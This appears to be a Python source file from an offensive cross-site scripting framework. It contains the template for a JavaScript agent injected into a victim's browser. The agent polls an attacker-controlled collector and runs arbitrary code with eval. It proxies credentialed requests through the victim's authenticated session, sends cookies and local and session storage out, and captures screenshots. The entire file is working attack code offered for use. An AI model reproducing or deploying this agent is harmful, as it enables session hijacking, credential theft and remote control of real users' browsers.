"""The persistent agent (agent.js) injected into the victim.

It keeps a channel open to our collector: polls /agent/poll for commands,
executes them in the victim's own origin, and posts results to /agent/result.

Command types:
  eval       - run arbitrary JS, return String(result)
  proxy      - fetch(url, {credentials:'include'}) IN THE VICTIM'S ORIGIN and
               return status + body. This is the reverse proxy: you browse the
               target through the victim's authenticated session, bypassing
               HttpOnly cookies and same-origin.
  screenshot - html2canvas snapshot
  cookies    - refresh document.cookie / storage
"""

AGENT_JS = r"""(function(){
  var BASE=%(base)r, TOKEN=%(token)r;
  var SID=(Math.random().toString(36).slice(2)+Date.now().toString(36));
  function J(o){return JSON.stringify(o)}
  function result(r){
    r.sid=SID;
    try{var x=new XMLHttpRequest();x.open('POST',BASE+'/agent/result',true);
      x.setRequestHeader('Content-Type','application/json');x.send(J(r));}catch(e){}
  }
  function run(c){
    var r={id:c.id};
    try{
      if(c.type==='eval'){
        var out=eval(c.code); r.output=(typeof out==='undefined')?'undefined':String(out);
        result(r);
      } else if(c.type==='proxy'){
        fetch(c.url,{credentials:'include'}).then(function(resp){
          r.status=resp.status; r.final_url=resp.url;
          var ct=resp.headers.get('content-type')||''; r.content_type=ct;
          return resp.text();
        }).then(function(t){ r.body=t; result(r); })
          .catch(function(e){ r.error=String(e); result(r); });
      } else if(c.type==='cookies'){
        r.output=J({cookies:document.cookie,
          local:window.localStorage,session:window.sessionStorage}); result(r);
      } else if(c.type==='screenshot'){
        var s=document.createElement('script'); s.src=BASE+'/html2canvas.js';
        s.onload=function(){ html2canvas(document.body,{logging:false}).then(function(cv){
          r.output=cv.toDataURL('image/png'); result(r);
        }).catch(function(e){r.error=String(e);result(r)}); };
        s.onerror=function(){r.error='html2canvas blocked';result(r)};
        document.body.appendChild(s);
      } else { r.error='unknown type'; result(r); }
    }catch(e){ r.error=String(e); result(r); }
  }
  function poll(){
    var u=BASE+'/agent/poll?sid='+SID+'&t='+encodeURIComponent(TOKEN)
      +'&url='+encodeURIComponent(location.href);
    fetch(u,{credentials:'omit'}).then(function(r){return r.json()}).then(function(cmds){
      (cmds||[]).forEach(run);
      setTimeout(poll,%(interval)d);
    }).catch(function(){ setTimeout(poll,5000); });
  }
  poll();
})();"""


def agent_js(base_url, token, interval_ms=2000):
    return AGENT_JS % {"base": base_url.rstrip("/"), "token": token,
                       "interval": interval_ms}
